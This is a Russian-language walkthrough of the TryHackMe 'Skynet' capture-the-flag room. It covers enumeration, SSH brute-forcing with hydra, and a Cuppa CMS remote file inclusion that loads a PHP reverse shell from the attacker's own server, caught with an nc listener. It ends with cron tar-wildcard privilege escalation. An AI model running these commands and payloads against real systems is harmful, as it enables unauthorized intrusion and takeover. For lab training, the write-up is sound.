# Skynet

*****
Основная задача - поиск скрытых директорий сайта ([enumeration](https://ivanovds.ru/CyberSec/Penetration_testing/?h=enumeration#enumeration)). [RFI](https://ivanovds.ru/CyberSec/web_applications/web_vulns/?h=rfi#rfi). [Эскалация привилегий в Linux.](https://ivanovds.ru/CyberSec/Penetration_testing/Privilege_escalation/)

Описание задания можно найти на [TryHackme](https://tryhackme.com/room/skynet)

### Сканирование 
Проведение разведки с nmap на предмет наличия открытых портов:

```Bash
sudo nmap -T4  -p- IP-ADDRESS
#После получения сведений о портах
sudo nmap -sV -sC -O -p 22,80 IP-ADDRESS 
```
 >Обнаружены открытые порты 22, 80, 110, 139, 143, 445.  
 >Получены версии, наименование ПО работающего на открытых портах

Обращаем внимание на 139/445 порты - на хосте развернут smb, его нужно изучить подробнее:

```Bash
sudo nmap --script smb-enum* IP-ADDRESS
```
>Находим анонимную шару, пользователя `SKYNET\milesdyson`, шару указанного пользователя (`\\IP-ADDRESS\milesdyson`) доступ к которой ограничен.

В анонимной шаре (`smbclient //IP-ADDRESS/Anonymous -N`) находим несколько файлов с логами в одном из которых имеется список различных слов похожих на пароли.

Пробуем подключится через ssh пользователем `milesdyson` пробуя пароли из списка:

```Bash
hydra -vvv -t 8 -I -l milesdyson -P ~/FILE_WITH_PASSWORD ssh://IP-ADDRESS
```
>Используется только 8 потоков, потому как если использовать больше, процесс начинает тупить из-за имеющего ограничения количества подключаемых хостов в ssh_config.

Подключится не удалось. Продолжаем разведку и сбор информации для нахождения других векторов атаки.

Изучаем главную страницу web приложения, не находим ничего интересного.
Проводим разведку с [gobuster](/CyberSec/Tools/gobuster) или [feroxbuster](/CyberSec/Tools/feroxbuster) для получения информации о имеющихся директориях и файлов `php`,`txt`,`js`,`cgi`,`html`,`htm`,`sh`:

```Bash
feroxbuster -u IP-ADDRESS -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 64 -x php,txt,js,cgi,html,htm,sh``

gobuster dir -t 64-u IP-ADDRESS -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -x php,txt,js,cgi,html,htm,sh``
```	
>Находим директорию `/squirrelmail`. Учитывая, что на машине имелись открытые порты 110 и 139, очевидно, что это почтовый web client. Переходим в него для изучения и работы с ним.

Пробуем авторизироваться через `milesdyson` используя пароли из списка.

> Это можно было сделать Гидрой, но так как паролей не много - перебрал вручную.

Получив доступ к почте, находим письмо в котором содержится пароль к шаре `/milesdyson`. Заходим туда, для поиска полезной информации:

```
smbclient //IP-ADDRESS/milesdyson -U SKYNET\milesdyson
```

Получаем информацию о том, что имеется скрытая директория, название которой состоит из мешанины символов, поэтому её нельзя было найти через `gobuster`. Переходим в этот раздел, изучаем source code и не находим ничего интересного.

!!!Info "Отступление"
    На этом этапе "пошел не туда". Обратив внимание на версию squirrel mail решил поискать для нее имеющиеся эксплойты на [exploit-db.com](https://www.exploit-db.com). Найдя такие, долго разбирался с ними и пытался эксплуатировать. В итоге идея не увенчалась успехом.


### RCE


Вернувшись к скрытой директории решил прогнать её через gobuster и нашел административную панель Cuppa CMS. Вернувшись на [exploit-db.com](https://www.exploit-db.com), нашел для неё уязвимость типа [RFI](https://ivanovds.ru/CyberSec/web_applications/web_vulns/?h=rfi#rfi) которую успешно эксплуатировал следующим образом:

1. Получил пример использования с exploit-db:
```
http://target/cuppa/alerts/alertConfigField.php?urlConfig=http://www.shell.com/shell.txt?
```
2. Подготовил PHP reverse shell. Использовал от [PentestMonkey](https://pentestmonkey.net/tools/web-shells/php-reverse-shell) сгенерированный на [revshels.com](https://www.revshells.com/PHP%20PentestMonkey?ip=127.0.0.1&port=9001&shell=%2Fbin%2Fsh&encoding=%2Fbin%2Fsh)

    !!! Warning "Не забывай"
        Не забывай поменять IP и порт. При замене не забывай про кавычки и прочие служебные символы

3. Через python http.server раздаем подготовленный PHP reverse shell:
```Bash
# Из директории с php-reverse-shell.sh
python3 -m http.server 8080
```
запускаем listener:
```
nc -lvnp $DESIRED-PORT
```
и эксплуатируем RFI уязвимость заставляя web сервер выполнять инструкции нашего скрипта:
```
http://TARGET-IP-ADDRESS/HIDDEN-DIRECTORY/administrator/alerts/alertConfigField.php?urlConfig=http://MY-IP-ADDRESS:PORT/php-reverse-shell.sh
``` 

Получаем shell, [стабилизируем](https://ivanovds.ru/CyberSec/Tools/netcat_nc/?h=стабилизация#_1), находим user флаг.


### Эскалация привилегий

Выясняем, что имеется уязвимая задача в `/etc/crontab` которая запускает tar архив с маской по всем файлам. [Эксплуатируем](https://ivanovds.ru/CyberSec/Penetration_testing/Privilege_escalation/?h=tar#cronjobs-tar) эту уязвимость, получаем root shell, находим root флаг.
